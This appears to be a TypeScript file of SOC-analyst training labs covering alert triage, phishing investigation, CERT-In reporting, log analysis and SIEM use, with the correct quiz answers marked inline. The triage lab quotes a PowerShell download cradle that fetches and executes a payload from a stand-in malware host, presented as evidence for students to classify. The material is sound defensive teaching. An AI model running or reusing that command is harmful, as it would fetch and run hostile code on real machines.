// SHADOWXLAB Complete Lab Definitions - Alert Triage Lab
import { LabDefinition, LabStep } from './LabEngine';
import { freeLabs } from './freeLabDefinitions';

// Alert Triage Lab - Complete with all phases
export const alertTriageLab: LabDefinition = {
  id: 'lab-alert-triage-001',
  title: 'Alert Triage Fundamentals',
  description: 'Learn the complete alert triage workflow from initial detection to classification. You will analyze a real suspicious PowerShell execution alert and make critical triage decisions.',
  moduleId: 11,
  difficulty: 'beginner',
  duration: 30,
  objectives: [
    'Understand the alert triage lifecycle',
    'Learn to distinguish between true positives and false positives',
    'Practice evidence collection and documentation',
    'Make appropriate escalation decisions'
  ],
  prerequisites: ['Module 9: SIEM Fundamentals', 'Module 6: Logs & Evidence'],
  passingScore: 70,
  tags: ['triage', 'siem', 'alerts', 'l1-skills'],
  steps: [
    // Phase 1: Concept Visualization
    {
      id: 0,
      phase: 'concept',
      title: 'Understanding Alert Triage',
      instruction: 'Alert triage is the process of quickly evaluating security alerts to determine if they represent real threats. Think of it like an emergency room nurse who prioritizes patients based on severity. Not every alert is a real attack - your job is to separate the signal from the noise.',
      learningOutcome: 'Understand what alert triage is and why it matters in a SOC',
      terminalOutput: [
        '[INFO] SOC receives ~10,000+ alerts daily',
        '[INFO] ~95% of alerts are false positives or low priority',
        '[INFO] Your job: Find the 5% that matter'
      ]
    },
    {
      id: 1,
      phase: 'concept',
      title: 'The Triage Decision Framework',
      instruction: 'Every alert you triage will result in one of these outcomes: TRUE POSITIVE (real threat - escalate), FALSE POSITIVE (not a threat - close), or NEEDS MORE INFO (investigate further). Let\'s see how this works in practice.',
      validation: {
        type: 'select',
        options: [
          { id: 'tp', label: 'True Positive - Confirmed malicious activity', isCorrect: true },
          { id: 'fp', label: 'False Positive - Benign activity incorrectly flagged', isCorrect: false },
          { id: 'inv', label: 'Needs Investigation - Insufficient data to decide', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! A True Positive is confirmed malicious activity that requires immediate response.',
          incorrect: 'Not quite. We\'re looking for the definition of a True Positive specifically.'
        }
      },
      learningOutcome: 'Learn the three possible outcomes of alert triage'
    },
    // Phase 2: Tool Introduction
    {
      id: 2,
      phase: 'tool_intro',
      title: 'Meet Your SIEM Dashboard',
      instruction: 'The SIEM (Security Information and Event Management) is your primary tool. It collects logs from across the organization and generates alerts when something suspicious happens. Key areas: Alert Queue, Alert Details, Raw Logs, and Enrichment Panel.',
      learningOutcome: 'Familiarize yourself with the SIEM interface components',
      terminalOutput: [
        '[SIEM] Loading dashboard...',
        '[SIEM] Connected to log sources: 47 active',
        '[SIEM] Alert queue: 12 pending',
        '[SIEM] Your assignment: ALERT-001 (Critical)'
      ]
    },
    // Phase 3: Guided Navigation
    {
      id: 3,
      phase: 'guided',
      title: 'Navigate to the Alert',
      instruction: 'Look at the Alert Queue on the left panel. You\'ll see alerts sorted by severity. CRITICAL alerts (red) must be addressed first. Click on ALERT-001 to view its details.',
      expectedAction: 'Click on ALERT-001: Suspicious PowerShell Execution',
      learningOutcome: 'Practice navigating the SIEM alert queue',
      terminalOutput: [
        '[SIEM] Alert selected: ALERT-001',
        '[SIEM] Loading alert details...',
        '[SIEM] Fetching related logs...'
      ]
    },
    // Phase 4: Demo Mode - Observe expert analysis
    {
      id: 4,
      phase: 'demo',
      title: 'Watch: Expert Alert Analysis',
      instruction: 'Watch how an experienced analyst reviews this alert. Notice they check: 1) WHAT happened (the alert itself), 2) WHO is involved (user, system), 3) WHEN it occurred (timeline), 4) WHERE in the network (source/destination), 5) WHY it might be malicious (context).',
      learningOutcome: 'Observe the systematic approach to alert investigation',
      terminalOutput: [
        '[DEMO] Analyst reviewing alert...',
        '[DEMO] Checking: Event type = PowerShell execution',
        '[DEMO] Checking: User = john.doe (Finance Dept)',
        '[DEMO] Checking: Time = 14:32:41 (during business hours)',
        '[DEMO] Checking: Source = WORKSTATION-015',
        '[DEMO] Checking: Command = Base64 encoded (SUSPICIOUS)',
        '[DEMO] Conclusion: Warrants investigation'
      ]
    },
    // Phase 5: Hands-On - Student performs analysis
    {
      id: 5,
      phase: 'hands_on',
      title: 'Analyze the Alert Details',
      instruction: 'Now it\'s your turn. Review the alert details below and identify the most concerning indicator:\n\n• Alert: Suspicious PowerShell Execution\n• User: john.doe\n• Command: powershell.exe -enc SQBFAFgAIAAo...\n• Source: WORKSTATION-015\n• Time: 14:32:41',
      validation: {
        type: 'select',
        options: [
          { id: 'encoded', label: 'Base64 encoded command (-enc flag)', isCorrect: true, feedback: 'Encoded commands are often used to hide malicious payloads' },
          { id: 'time', label: 'Execution during business hours', isCorrect: false, feedback: 'Business hours execution is actually normal' },
          { id: 'user', label: 'User from Finance department', isCorrect: false, feedback: 'Department alone isn\'t suspicious' },
          { id: 'workstation', label: 'Standard workstation name', isCorrect: false, feedback: 'The naming convention is normal' }
        ],
        feedback: {
          correct: 'Excellent! Base64 encoded PowerShell commands are a major red flag. Attackers use encoding to bypass detection and hide malicious scripts.',
          incorrect: 'Think about what attackers do to hide their activities. Which of these would help them avoid detection?'
        }
      },
      learningOutcome: 'Identify suspicious indicators in PowerShell alerts',
      consequence: {
        correct: { message: 'Good instinct! You spotted the key indicator.', riskScoreChange: 0 },
        incorrect: { message: 'Missed indicator - review PowerShell attack patterns', riskScoreChange: 5 }
      },
      timeLimit: 120
    },
    {
      id: 6,
      phase: 'hands_on',
      title: 'Check Related Evidence',
      instruction: 'Before making a triage decision, check for correlated evidence. The SIEM shows these related alerts:\n\n• ALERT-002: Failed login attempts from external IP (same user)\n• ALERT-003: C2 communication detected (same host)\n\nWhat does this correlation tell you?',
      validation: {
        type: 'select',
        options: [
          { id: 'attack_chain', label: 'This appears to be part of a coordinated attack chain', isCorrect: true },
          { id: 'coincidence', label: 'These are probably unrelated events', isCorrect: false },
          { id: 'false_positive', label: 'Multiple alerts = likely false positive', isCorrect: false },
          { id: 'more_info', label: 'Need to check with the user first', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Multiple related alerts on the same user/host often indicate an attack chain. Failed logins → PowerShell execution → C2 traffic is a classic intrusion pattern.',
          incorrect: 'When you see multiple alerts on the same entity in a short timeframe, consider how they might be connected.'
        }
      },
      learningOutcome: 'Correlate multiple alerts to identify attack patterns',
      consequence: {
        correct: { 
          message: 'Attack chain identified!', 
          terminalOutput: ['[ANALYSIS] Attack chain correlation confirmed', '[ANALYSIS] Pattern: Initial Access → Execution → C2'] 
        },
        incorrect: { 
          message: 'Missed correlation - attack progresses', 
          alertsChange: 1,
          riskScoreChange: 10 
        }
      }
    },
    {
      id: 7,
      phase: 'hands_on',
      title: 'Decode the Evidence',
      instruction: 'The encoded PowerShell command decodes to:\n\nIEX (New-Object Net.WebClient).downloadstring(\'https://malware.com/payload\')\n\nThis command downloads and executes code from the internet. What is your triage classification?',
      validation: {
        type: 'select',
        options: [
          { id: 'true_positive', label: 'TRUE POSITIVE - Confirmed malware delivery', isCorrect: true },
          { id: 'false_positive', label: 'FALSE POSITIVE - Legitimate software update', isCorrect: false },
          { id: 'suspicious', label: 'SUSPICIOUS - Need user confirmation', isCorrect: false },
          { id: 'benign', label: 'BENIGN - Normal IT activity', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! This is a classic "download cradle" - a technique to download and execute malware. Combined with the C2 traffic, this is a confirmed True Positive.',
          incorrect: 'Downloading and executing code from an external URL is almost never legitimate, especially when combined with C2 traffic.'
        }
      },
      learningOutcome: 'Make accurate triage classifications based on evidence',
      consequence: {
        correct: { 
          message: 'Correct classification!', 
          terminalOutput: ['[TRIAGE] Classification: TRUE POSITIVE', '[TRIAGE] Severity: CRITICAL', '[TRIAGE] Ready for escalation'] 
        },
        incorrect: { 
          message: 'Wrong classification - malware executing', 
          alertsChange: 2,
          riskScoreChange: 15,
          slaImpact: 'warning'
        }
      },
      timeLimit: 90
    },
    // Phase 6: Interpretation
    {
      id: 8,
      phase: 'interpret',
      title: 'Document Your Findings',
      instruction: 'Good documentation is critical for L2 escalation and incident response. What key information must be included in your triage notes?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'timeline', label: 'Timeline of events', isCorrect: true },
          { id: 'iocs', label: 'Indicators of Compromise (IOCs)', isCorrect: true },
          { id: 'impact', label: 'Affected systems and users', isCorrect: true },
          { id: 'weather', label: 'Current weather conditions', isCorrect: false },
          { id: 'recommendation', label: 'Recommended actions', isCorrect: true }
        ],
        feedback: {
          correct: 'Perfect! Your notes should include timeline, IOCs, impact assessment, and recommendations. This gives L2 analysts everything they need.',
          incorrect: 'Focus on security-relevant information: timeline, IOCs, impact, and recommendations.',
          partial: 'Good start! Make sure to include ALL security-relevant information.'
        }
      },
      learningOutcome: 'Document findings for escalation and audit trail'
    },
    {
      id: 9,
      phase: 'interpret',
      title: 'Escalation Decision',
      instruction: 'Based on your analysis, this is a confirmed intrusion. SLA requires escalation within 15 minutes for Critical alerts. You have 8 minutes remaining. Who should receive this escalation?',
      validation: {
        type: 'select',
        options: [
          { id: 'l2', label: 'L2 SOC Analyst + Incident Response Team', isCorrect: true },
          { id: 'manager', label: 'SOC Manager only', isCorrect: false },
          { id: 'user', label: 'The affected user (john.doe)', isCorrect: false },
          { id: 'wait', label: 'Wait and gather more information', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Critical confirmed incidents go to L2 AND the IR team. The SOC Manager will be notified automatically through the escalation workflow.',
          incorrect: 'For a confirmed critical incident with active C2, you need immediate technical response. Who can actually contain the threat?'
        }
      },
      learningOutcome: 'Make appropriate escalation decisions within SLA',
      consequence: {
        correct: { 
          message: 'Escalation successful!', 
          slaImpact: 'none',
          terminalOutput: ['[ESCALATE] Ticket created: INC-2024-001', '[ESCALATE] Assigned to: L2 Team + IR', '[ESCALATE] SLA: Met (8 minutes remaining)']
        },
        incorrect: { 
          message: 'Delay in escalation', 
          slaImpact: 'breach',
          riskScoreChange: 20
        }
      },
      timeLimit: 60
    },
    // Phase 7: Takeaway
    {
      id: 10,
      phase: 'takeaway',
      title: 'Lab Complete - Key Takeaways',
      instruction: 'Congratulations! You successfully triaged a real attack scenario. Key lessons:\n\n✓ Encoded commands = Red flag\n✓ Correlate multiple alerts on same entity\n✓ Download + Execute = Malware delivery\n✓ Document everything for L2\n✓ Escalate within SLA\n\nThis pattern (Failed Auth → PowerShell → C2) is extremely common in real intrusions.',
      learningOutcome: 'Internalize the complete alert triage workflow',
      terminalOutput: [
        '[LAB] ==========================================',
        '[LAB] Lab Complete: Alert Triage Fundamentals',
        '[LAB] ==========================================',
        '[LAB] You identified a multi-stage intrusion',
        '[LAB] MITRE ATT&CK: T1059.001 → T1071.001',
        '[LAB] Real-world pattern: Credential theft → Execution → C2',
        '[LAB] ==========================================',
        '[LAB] Achievement Unlocked: First Triage! 🏆'
      ]
    }
  ]
};

// Phishing Investigation Lab
export const phishingInvestigationLab: LabDefinition = {
  id: 'lab-phishing-001',
  title: 'Phishing Email Investigation',
  description: 'Investigate a reported phishing email, analyze headers, extract IOCs, and determine if any users clicked the malicious link.',
  moduleId: 17,
  difficulty: 'intermediate',
  duration: 45,
  objectives: [
    'Analyze email headers to identify spoofing',
    'Extract indicators of compromise (IOCs)',
    'Trace user click activity',
    'Recommend containment actions'
  ],
  prerequisites: ['Module 11: Alert Triage', 'Module 5: Threat Landscape'],
  passingScore: 75,
  tags: ['phishing', 'email', 'ioc', 'investigation'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'Phishing Attack Overview',
      instruction: 'Phishing is the #1 initial access vector for cyberattacks. Attackers send deceptive emails to trick users into clicking malicious links or providing credentials. As an L1 analyst, you\'ll often investigate reported phishing attempts.',
      learningOutcome: 'Understand phishing as an attack vector',
      terminalOutput: [
        '[INFO] 91% of cyberattacks start with phishing',
        '[INFO] Average cost per phishing incident: $4.65M',
        '[INFO] Your investigation can stop an attack in progress'
      ]
    },
    {
      id: 1,
      phase: 'tool_intro',
      title: 'Email Analysis Tools',
      instruction: 'You\'ll use several tools for phishing investigation:\n\n• Email Gateway logs - shows delivery path\n• URL analysis tools - checks link reputation\n• Proxy logs - shows who clicked\n• Threat Intelligence - known bad indicators',
      learningOutcome: 'Know the tools used for phishing investigation',
      terminalOutput: [
        '[TOOLS] Email Gateway: Proofpoint',
        '[TOOLS] URL Analysis: VirusTotal, URLScan.io',
        '[TOOLS] Proxy: Zscaler logs available',
        '[TOOLS] TI Feed: Connected to MISP'
      ]
    },
    {
      id: 2,
      phase: 'guided',
      title: 'Review the Reported Email',
      instruction: 'A user reported this email:\n\nFrom: IT-Support@microsoft-verify.com\nSubject: URGENT: Your password expires in 24 hours\nBody: Click here to update your password immediately\nLink: hxxps://microsoft-verify[.]com/update\n\nWhat\'s your first action?',
      validation: {
        type: 'select',
        options: [
          { id: 'headers', label: 'Analyze email headers for spoofing indicators', isCorrect: true },
          { id: 'click', label: 'Click the link to see what it does', isCorrect: false },
          { id: 'delete', label: 'Delete the email immediately', isCorrect: false },
          { id: 'reply', label: 'Reply asking if it\'s legitimate', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Always start with header analysis. Never click suspicious links!',
          incorrect: 'Never click suspicious links! Start with header analysis to find spoofing indicators.'
        }
      },
      learningOutcome: 'Apply safe investigation practices'
    },
    {
      id: 3,
      phase: 'hands_on',
      title: 'Analyze Email Headers',
      instruction: 'Email header analysis reveals:\n\n• Return-Path: <bounce@evil-server.ru>\n• X-Originating-IP: 185.220.101.45\n• SPF: FAIL\n• DKIM: FAIL\n• From domain: microsoft-verify.com (registered 2 days ago)\n\nWhat do these headers tell you?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'spoof', label: 'Email is spoofed (SPF/DKIM fail)', isCorrect: true },
          { id: 'new_domain', label: 'Domain is newly registered (suspicious)', isCorrect: true },
          { id: 'russia', label: 'Origin is from suspicious IP', isCorrect: true },
          { id: 'legit', label: 'Email appears legitimate', isCorrect: false }
        ],
        feedback: {
          correct: 'Excellent analysis! All three red flags confirm this is a phishing email.',
          incorrect: 'Review the headers again - SPF/DKIM failures and new domains are major red flags.'
        }
      },
      learningOutcome: 'Identify spoofing indicators in email headers'
    },
    {
      id: 4,
      phase: 'hands_on',
      title: 'Check for Clicks',
      instruction: 'Query the proxy logs to see if anyone clicked the malicious link.\n\nResults:\n• 10:15:23 - jane.smith - microsoft-verify.com - ALLOWED\n• 10:17:45 - rahul.verma - microsoft-verify.com - BLOCKED\n• 10:22:11 - guest_contractor - microsoft-verify.com - ALLOWED\n\nHow many users potentially compromised?',
      validation: {
        type: 'select',
        options: [
          { id: 'two', label: '2 users - jane.smith and guest_contractor', isCorrect: true },
          { id: 'three', label: '3 users - all who clicked', isCorrect: false },
          { id: 'one', label: '1 user - only jane.smith', isCorrect: false },
          { id: 'zero', label: '0 users - all were blocked', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Two users reached the site (ALLOWED). One was blocked by the proxy. Focus on the two who got through.',
          incorrect: 'Check the proxy status. ALLOWED means they reached the site, BLOCKED means they didn\'t.'
        }
      },
      learningOutcome: 'Trace user activity from proxy logs',
      consequence: {
        correct: { message: 'Affected users identified', terminalOutput: ['[PROXY] Affected users: jane.smith, guest_contractor'] },
        incorrect: { message: 'Missed affected users', alertsChange: 1 }
      }
    },
    {
      id: 5,
      phase: 'hands_on',
      title: 'Extract IOCs',
      instruction: 'Document all Indicators of Compromise for blocking and threat intel sharing.',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'domain', label: 'microsoft-verify.com', isCorrect: true },
          { id: 'ip', label: '185.220.101.45', isCorrect: true },
          { id: 'email', label: 'IT-Support@microsoft-verify.com', isCorrect: true },
          { id: 'subject', label: 'URGENT: Your password expires', isCorrect: true },
          { id: 'microsoft', label: 'microsoft.com', isCorrect: false }
        ],
        feedback: {
          correct: 'Perfect! All malicious indicators captured. These will be blocked organization-wide.',
          incorrect: 'Don\'t block legitimate domains like microsoft.com. Focus on the attacker infrastructure.'
        }
      },
      learningOutcome: 'Extract and document IOCs from phishing emails'
    },
    {
      id: 6,
      phase: 'interpret',
      title: 'Recommend Actions',
      instruction: 'Based on your investigation, what containment actions should be taken?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'block', label: 'Block IOCs at email gateway and proxy', isCorrect: true },
          { id: 'reset', label: 'Force password reset for affected users', isCorrect: true },
          { id: 'scan', label: 'Scan affected endpoints for malware', isCorrect: true },
          { id: 'delete_all', label: 'Delete email from all mailboxes', isCorrect: true },
          { id: 'fire', label: 'Terminate users who clicked', isCorrect: false }
        ],
        feedback: {
          correct: 'Comprehensive response plan! Technical containment + user remediation.',
          incorrect: 'Punishing users isn\'t a security control. Focus on technical containment.'
        }
      },
      learningOutcome: 'Develop appropriate containment recommendations'
    },
    {
      id: 7,
      phase: 'takeaway',
      title: 'Investigation Complete',
      instruction: 'You successfully investigated a phishing campaign!\n\nKey skills demonstrated:\n✓ Safe email analysis\n✓ Header spoofing detection\n✓ User impact assessment\n✓ IOC extraction\n✓ Containment planning\n\nThis phishing campaign was stopped before credentials were harvested.',
      learningOutcome: 'Complete a full phishing investigation workflow',
      terminalOutput: [
        '[LAB] Phishing Investigation Complete',
        '[LAB] Campaign blocked across organization',
        '[LAB] Affected users: Credentials reset',
        '[LAB] IOCs shared with threat intel platform',
        '[LAB] Achievement: Phish Hunter 🎣'
      ]
    }
  ]
};

// CERT-In Reporting Lab
export const certInReportingLab: LabDefinition = {
  id: 'lab-certin-001',
  title: 'CERT-In Incident Reporting',
  description: 'Practice the mandatory 6-hour incident reporting requirement under CERT-In Directions 2022. Learn to identify reportable incidents and complete the reporting workflow.',
  moduleId: 16,
  difficulty: 'intermediate',
  duration: 40,
  objectives: [
    'Identify CERT-In reportable incidents',
    'Understand the 6-hour reporting deadline',
    'Complete the incident report form',
    'Document evidence for regulatory compliance'
  ],
  prerequisites: ['Module 14: Incident Response', 'Module 16: GRC & Compliance'],
  passingScore: 80,
  tags: ['compliance', 'cert-in', 'incident-reporting', 'india'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'CERT-In Reporting Requirements',
      instruction: 'CERT-In Directions 2022 mandate that certain cyber incidents MUST be reported within 6 HOURS of detection. This is a legal requirement in India with penalties for non-compliance.',
      learningOutcome: 'Understand CERT-In mandatory reporting requirements',
      terminalOutput: [
        '[LEGAL] CERT-In Directions dated 28.04.2022',
        '[LEGAL] Reporting deadline: 6 hours from detection',
        '[LEGAL] Penalty for non-compliance: Up to ₹1 Crore',
        '[LEGAL] Your SOC must have documented procedures'
      ]
    },
    {
      id: 1,
      phase: 'concept',
      title: 'Reportable Incident Types',
      instruction: 'Not all incidents require CERT-In reporting. Mandatory reporting categories include:\n\n• Targeted scanning/probing\n• Compromise of critical systems\n• Unauthorized access to data\n• Website defacement\n• Malware attacks\n• Data breaches\n• Ransomware attacks',
      learningOutcome: 'Know which incidents require CERT-In reporting',
      validation: {
        type: 'select',
        options: [
          { id: 'ransomware', label: 'Ransomware attack on production servers', isCorrect: true },
          { id: 'spam', label: 'User received spam email', isCorrect: false },
          { id: 'patch', label: 'Missed security patch', isCorrect: false },
          { id: 'policy', label: 'Policy violation - USB usage', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Ransomware is a mandatory reporting category. The 6-hour clock starts now.',
          incorrect: 'Review the reportable categories. Not all security events require CERT-In reporting.'
        }
      }
    },
    {
      id: 2,
      phase: 'hands_on',
      title: 'Clock Starts - Incident Detected',
      instruction: 'CRITICAL: Ransomware detected on SERVER-FILE01 at 14:30 IST.\n\nThe 6-hour clock has started. Deadline: 20:30 IST.\n\nWhat information must you gather for the report?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'when', label: 'Date and time of incident detection', isCorrect: true },
          { id: 'what', label: 'Nature and type of incident', isCorrect: true },
          { id: 'systems', label: 'Affected systems and IP addresses', isCorrect: true },
          { id: 'impact', label: 'Initial impact assessment', isCorrect: true },
          { id: 'lunch', label: 'What the admin had for lunch', isCorrect: false }
        ],
        feedback: {
          correct: 'All essential information identified. Start documenting immediately.',
          incorrect: 'Focus on security-relevant information required by CERT-In.'
        }
      },
      learningOutcome: 'Gather required information for CERT-In reporting',
      timeLimit: 180
    },
    {
      id: 3,
      phase: 'hands_on',
      title: 'Complete Report Form',
      instruction: 'Fill in the CERT-In incident report:\n\nOrganization: SHADOWXLAB Pvt Ltd\nIncident Type: ?\nSeverity: ?\nAffected Systems: SERVER-FILE01 (10.0.2.50)\nData Impact: Customer records potentially encrypted',
      validation: {
        type: 'select',
        options: [
          { id: 'correct', label: 'Ransomware Attack - Critical Severity', isCorrect: true },
          { id: 'malware', label: 'General Malware - Medium Severity', isCorrect: false },
          { id: 'probe', label: 'Scanning Activity - Low Severity', isCorrect: false },
          { id: 'unauthorized', label: 'Unauthorized Access - High Severity', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct classification! Ransomware on production with customer data is Critical.',
          incorrect: 'Ransomware affecting customer data is the most severe category.'
        }
      },
      learningOutcome: 'Accurately classify incidents for regulatory reporting'
    },
    {
      id: 4,
      phase: 'interpret',
      title: 'Evidence Preservation',
      instruction: 'CERT-In may request evidence during investigation. What must you preserve?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'logs', label: 'All system and security logs', isCorrect: true },
          { id: 'ransom', label: 'Ransom note and attacker communication', isCorrect: true },
          { id: 'samples', label: 'Malware samples (if safe to capture)', isCorrect: true },
          { id: 'timeline', label: 'Incident timeline documentation', isCorrect: true },
          { id: 'coffee', label: 'Coffee machine logs', isCorrect: false }
        ],
        feedback: {
          correct: 'Comprehensive evidence preservation. This supports both CERT-In and potential law enforcement.',
          incorrect: 'Focus on digital evidence related to the incident.'
        }
      },
      learningOutcome: 'Preserve evidence for regulatory compliance'
    },
    {
      id: 5,
      phase: 'takeaway',
      title: 'Report Submitted',
      instruction: 'You successfully completed the CERT-In report within the 6-hour deadline!\n\nKey compliance actions:\n✓ Identified reportable incident immediately\n✓ Gathered required information\n✓ Classified severity correctly\n✓ Preserved evidence\n✓ Submitted report before deadline\n\nRemember: The 6-hour clock never stops, even at night or weekends.',
      learningOutcome: 'Complete CERT-In reporting within regulatory timeframe',
      terminalOutput: [
        '[LEGAL] CERT-In Report Submitted: INC-2024-0042',
        '[LEGAL] Submission Time: 18:45 IST (1h 45m before deadline)',
        '[LEGAL] Status: Compliant',
        '[LEGAL] Evidence Package: Preserved',
        '[LEGAL] Achievement: Compliance Champion 📋'
      ]
    }
  ]
};

// Log Analysis Lab - Module 6
export const logAnalysisLab: LabDefinition = {
  id: 'lab-log-analysis-001',
  title: 'Log Analysis Fundamentals',
  description: 'Learn to read and interpret various log types including authentication logs, firewall logs, and system events.',
  moduleId: 6,
  difficulty: 'beginner',
  duration: 25,
  objectives: [
    'Read and interpret authentication logs',
    'Identify normal vs. suspicious patterns',
    'Correlate events across log sources',
    'Extract relevant evidence'
  ],
  prerequisites: ['Module 3: Operating Systems'],
  passingScore: 70,
  tags: ['logs', 'analysis', 'fundamentals'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'Why Logs Matter',
      instruction: 'Logs are the foundation of security monitoring. Every action on a system generates logs - logins, file access, network connections, process execution. As a SOC analyst, logs are your eyes into what happened.',
      learningOutcome: 'Understand the importance of log analysis in security operations',
      terminalOutput: [
        '[INFO] Average organization generates 2TB+ of logs daily',
        '[INFO] Logs provide: Who, What, When, Where',
        '[INFO] Critical for detection, investigation, and compliance'
      ]
    },
    {
      id: 1,
      phase: 'tool_intro',
      title: 'Log Types Overview',
      instruction: 'Common log types you will encounter:\n\n• Authentication Logs (Windows Event ID 4624/4625)\n• Firewall Logs (allowed/denied traffic)\n• DNS Logs (domain queries)\n• Web Proxy Logs (HTTP requests)\n• Endpoint Logs (process execution)',
      learningOutcome: 'Know the major categories of security-relevant logs',
      terminalOutput: [
        '[SIEM] Connected log sources: 47',
        '[SIEM] Auth logs: Windows AD, Linux PAM',
        '[SIEM] Network logs: Firewall, Proxy, DNS',
        '[SIEM] Endpoint logs: EDR agent'
      ]
    },
    {
      id: 2,
      phase: 'hands_on',
      title: 'Read an Authentication Log',
      instruction: 'Analyze this Windows authentication event:\n\nEvent ID: 4625 (Failed Login)\nUser: admin\nSource IP: 192.168.1.45\nTime: 03:42:15\nLogon Type: 10 (Remote Interactive)\nFailure Reason: Wrong Password\n\nWhat does this tell you?',
      validation: {
        type: 'select',
        options: [
          { id: 'correct', label: 'Someone tried to RDP as admin with wrong password at 3AM', isCorrect: true },
          { id: 'success', label: 'Admin successfully logged in', isCorrect: false },
          { id: 'normal', label: 'Normal business activity', isCorrect: false },
          { id: 'local', label: 'Local console login attempt', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Event 4625 = failed login, Logon Type 10 = RDP, at 3AM = suspicious timing.',
          incorrect: 'Review the event details. Event 4625 indicates a failed login attempt.'
        }
      },
      learningOutcome: 'Interpret Windows authentication events'
    },
    {
      id: 3,
      phase: 'hands_on',
      title: 'Identify Attack Pattern',
      instruction: 'Here are multiple events from the same source IP:\n\n03:42:15 - 4625 - admin - Failed\n03:42:17 - 4625 - administrator - Failed\n03:42:19 - 4625 - root - Failed\n03:42:21 - 4625 - sa - Failed\n03:42:23 - 4624 - guest - Success\n\nWhat attack pattern is this?',
      validation: {
        type: 'select',
        options: [
          { id: 'password_spray', label: 'Password spraying/brute force attack', isCorrect: true },
          { id: 'normal', label: 'Users having password issues', isCorrect: false },
          { id: 'maintenance', label: 'IT performing maintenance', isCorrect: false },
          { id: 'single_user', label: 'One user forgot their password', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Multiple accounts tried in sequence = credential attack. The guest login success is concerning!',
          incorrect: 'Multiple different usernames from one IP in quick succession is an attack pattern.'
        }
      },
      learningOutcome: 'Recognize credential attack patterns in logs',
      consequence: {
        correct: { message: 'Attack pattern identified!', terminalOutput: ['[ALERT] Credential attack detected'] },
        incorrect: { message: 'Attack missed - guest account compromised', alertsChange: 2 }
      }
    },
    {
      id: 4,
      phase: 'interpret',
      title: 'Build the Timeline',
      instruction: 'Good log analysis creates a timeline. Based on the logs, what happened and in what order?',
      validation: {
        type: 'select',
        options: [
          { id: 'correct', label: 'Attacker brute-forced accounts, found guest enabled, gained access', isCorrect: true },
          { id: 'wrong1', label: 'Guest user logged in normally', isCorrect: false },
          { id: 'wrong2', label: 'Admin performed security testing', isCorrect: false },
          { id: 'wrong3', label: 'No correlation between events', isCorrect: false }
        ],
        feedback: {
          correct: 'Excellent timeline reconstruction! This is exactly what happened.',
          incorrect: 'Look at the sequence - failed attempts then success on a weak account.'
        }
      },
      learningOutcome: 'Reconstruct attack timelines from log evidence'
    },
    {
      id: 5,
      phase: 'takeaway',
      title: 'Lab Complete',
      instruction: 'You successfully analyzed authentication logs and identified an attack!\n\nKey skills:\n✓ Reading event IDs and logon types\n✓ Identifying suspicious timing\n✓ Recognizing attack patterns\n✓ Building incident timelines\n\nLogs tell a story - your job is to read it.',
      learningOutcome: 'Apply log analysis skills to detect security incidents',
      terminalOutput: [
        '[LAB] Log Analysis Complete',
        '[LAB] Achievement: Log Detective 🔍'
      ]
    }
  ]
};

// SIEM Operations Lab - Module 9
export const siemOperationsLab: LabDefinition = {
  id: 'lab-siem-ops-001',
  title: 'SIEM Dashboard Operations',
  description: 'Master the SIEM interface - queue management, alert filtering, correlation, and dashboard navigation.',
  moduleId: 9,
  difficulty: 'beginner',
  duration: 30,
  objectives: [
    'Navigate the SIEM dashboard effectively',
    'Filter and prioritize alert queues',
    'Use correlation features',
    'Create basic saved searches'
  ],
  prerequisites: ['Module 6: Logs & Evidence'],
  passingScore: 70,
  tags: ['siem', 'dashboard', 'operations'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'SIEM Overview',
      instruction: 'A SIEM (Security Information and Event Management) collects logs from everywhere, correlates them, and generates alerts. It\'s the central nervous system of a SOC.',
      learningOutcome: 'Understand SIEM role in security operations',
      terminalOutput: [
        '[SIEM] Collecting from 47 log sources',
        '[SIEM] Processing 50,000 events/second',
        '[SIEM] Correlation rules active: 312',
        '[SIEM] Alert queue: 23 pending'
      ]
    },
    {
      id: 1,
      phase: 'guided',
      title: 'Navigate the Alert Queue',
      instruction: 'The alert queue is your primary workspace. Alerts are color-coded:\n\n🔴 CRITICAL - Respond immediately\n🟠 HIGH - Respond within 1 hour\n🟡 MEDIUM - Respond within 4 hours\n🟢 LOW - Respond within 24 hours\n\nWhich should you investigate first?',
      validation: {
        type: 'select',
        options: [
          { id: 'critical', label: 'Critical alerts, then work down by severity', isCorrect: true },
          { id: 'newest', label: 'Newest alerts regardless of severity', isCorrect: false },
          { id: 'oldest', label: 'Oldest alerts first', isCorrect: false },
          { id: 'random', label: 'Whatever looks interesting', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Always prioritize by severity. Critical threats need immediate response.',
          incorrect: 'Severity-based prioritization ensures you handle the most dangerous threats first.'
        }
      },
      learningOutcome: 'Apply proper alert prioritization'
    },
    {
      id: 2,
      phase: 'hands_on',
      title: 'Filter Your Queue',
      instruction: 'Your shift focuses on endpoint threats. How would you filter the queue?\n\nOptions:\n• Category: Endpoint\n• Severity: Critical + High\n• Status: New\n• Source: Your assigned hosts',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'category', label: 'Filter by Category: Endpoint', isCorrect: true },
          { id: 'severity', label: 'Filter by Severity: Critical + High', isCorrect: true },
          { id: 'status', label: 'Filter by Status: New (unacknowledged)', isCorrect: true },
          { id: 'source', label: 'Filter by assigned hosts', isCorrect: true },
          { id: 'all', label: 'Show all 10,000 alerts', isCorrect: false }
        ],
        feedback: {
          correct: 'Great filtering strategy! This focuses your attention effectively.',
          incorrect: 'Multiple filters help narrow down to relevant, actionable alerts.'
        }
      },
